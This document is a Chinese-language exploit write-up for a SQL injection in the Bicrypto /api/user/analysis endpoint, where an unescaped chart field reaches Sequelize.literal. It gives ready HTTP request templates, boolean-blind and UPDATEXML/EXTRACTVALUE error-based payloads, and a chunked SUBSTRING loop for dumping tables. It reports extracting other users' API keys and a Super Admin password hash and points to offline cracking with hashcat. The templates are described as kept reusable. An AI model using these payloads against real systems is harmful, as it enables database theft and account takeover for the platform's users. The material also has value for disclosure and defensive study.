# Bicrypto /api/user/analysis — kpis[].aggregation.field 未转义拼接 → Sequelize.literal 报错型/布尔盲注（任意读库）

## 根因
`utils/chart.js` 把 body 里 `kpis[].aggregation.field`（及 `charts[].config.field`）**原样**拼进
`CASE WHEN <field> = '<value>' THEN 1 ELSE 0 END` 交给 `Sequelize.literal` 执行。
只有 `value` 做了单引号转义，`field` 完全未过滤 → 注入点在 CASE WHEN 的条件表达式位置，
可自由放任意 SQL 表达式（包括子查询），回显走两条通道：布尔差分（kpis[0].value）与报错带外（HTTP 500 message）。
源码依据（本地 dist v6.3.0）：`utils/chart.js`、`api/user/analysis.post.js`、`db.js`。

## 前置条件
1. 任意自注册普通账号即可（roleId=55，注册即发 sessionId Cookie，**无需邮箱验证**）。
2. 该账号名下至少有 1 行数据做阳性对照（自建 supportTicket 工单即可，建 1~3 张）。

## 复现步骤

### ① 布尔对照（确认注入点被当作 SQL 执行）
```
POST /api/user/analysis HTTP/1.1
Host: <target>
Cookie: sessionId=<自注册会话>
Content-Type: application/json

{"model":"supportTicket","timeframe":"24h","charts":[],
 "kpis":[{"id":"k1","title":"T","metric":"m1",
   "aggregation":{"field":"1=1 OR id","value":"nope"}}],
 "modelConfig":{}}
```
判据（分叉必须同时成立，排除 WAF/缓存伪造）：
- `field="1=1 OR id"` → 200，`kpis[0].value` = 该用户该 model 全部行数（如自建 3 张工单 → 3）
- `field="1=2 AND id"` → 200，`kpis[0].value` = 0
- 附加 sanity：`field="id"` + `value=<自己某工单UUID>` → 1；value 换随机串 → 0

### ② 报错带外（子查询结果进数据库错误消息，原样返回前端）
```
field="UPDATEXML(1,CONCAT(0x7e,(SELECT DATABASE()),0x7e),1) OR id"
→ HTTP 500 {"message":"XPATH syntax error: '~<database>~'","statusCode":500}
field="EXTRACTVALUE(1,CONCAT(0x7e,(SELECT VERSION()),0x7e)) OR id"
→ 500 "~<version>~"   （MariaDB 10.11.x 实例）
field="UPDATEXML(1,CONCAT(0x7e,(SELECT CURRENT_USER()),0x7e),1) OR id"
→ 500 "~<db_user>@localhost~"
```

### ③ 任意拖库（报错消息截断 32 字符 → SUBSTRING 分块迭代）
```
field="UPDATEXML(1,CONCAT(0x7e,SUBSTRING((SELECT GROUP_CONCAT(id,userId,`key`) FROM api_key),1,28),0x7e),1) OR id"
→ 500 "~<api_key 首 28 字节>~"；把 1,28 改成 29,28、57,28 … 迭代拖完整行
```
已实测拖出：他人 API Key（api_key 表，含 id|userId|key 列）与 Super Admin 账号 argon2id 口令哈希（user.password 列）→ **任意读库成立**。
（原值已脱敏为 <REDACTED>，列名/表名/拼接模板保留可复用。）

## 失败时的常见原因
- 401/403：sessionId 无效——重新登录自注册号拿 Cookie。
- 布尔通道全 0 无法分叉：账号名下无数据，先自建 1 行对照数据。
- 500 但 message 里没有 XPATH error：网关/框架吞了数据库错误，改走布尔盲注通道（①）。
- 表达式语法错误：注入点在 `CASE WHEN <field> = '<value>'` 内，表达式结尾必须兜底 `OR id` / `AND id` 之类，保证拼接后语法合法。
- GROUP_CONCAT 超长被截断：配合 SUBSTRING(x,offset,28) 分块，每次 ≤28 字节。

## 证据原文（2026-11-05 实测，凭据已脱敏）
- 布尔：field=id/value=<工单UUID> → 1；value=nope → 0；"1=1 OR id" → 3；"1=2 AND id" → 0
- 报错：'~<database>~' / '~10.11.19-MariaDB-0+deb12u1~' / '~<db_user>@localhost~'
- 拖库：`SELECT CONCAT_WS('|',id,userId,`key`,name,type,ipWhitelist) FROM api_key` → `049170bf-…|73a15042-…|<REDACTED_API_KEY>|test|user|[]`
  `SELECT password FROM user WHERE email='<REDACTED_EMAIL>'` → `<REDACTED_ARGON2ID_HASH>`
  （哈希参数结构：argon2id v=19 m=65536 t=3 p=4，可离线爆破或转 hashcat mode 64000）